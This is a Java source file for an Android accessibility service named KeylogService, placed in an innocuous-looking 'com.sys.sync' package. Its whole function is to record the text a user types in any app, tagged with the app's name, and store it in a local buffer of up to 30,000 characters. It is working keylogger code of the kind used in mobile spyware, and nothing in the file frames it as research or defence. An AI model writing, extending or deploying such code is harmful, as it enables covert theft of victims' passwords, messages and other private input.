package com.sys.sync;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import android.content.SharedPreferences;
import android.content.Context;

public class KeylogService extends AccessibilityService {
    private static final String PREF = "keylog";

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            CharSequence text = event.getText().isEmpty() ? null : event.getText().get(0);
            if (text != null) {
                SharedPreferences sp = getSharedPreferences(PREF, Context.MODE_PRIVATE);
                String current = sp.getString("buffer", "");
                current += event.getPackageName() + ": " + text + "\n";
                if (current.length() > 30000) current = current.substring(current.length() - 30000);
                sp.edit().putString("buffer", current).apply();
            }
        }
    }
    @Override public void onInterrupt() {}
}
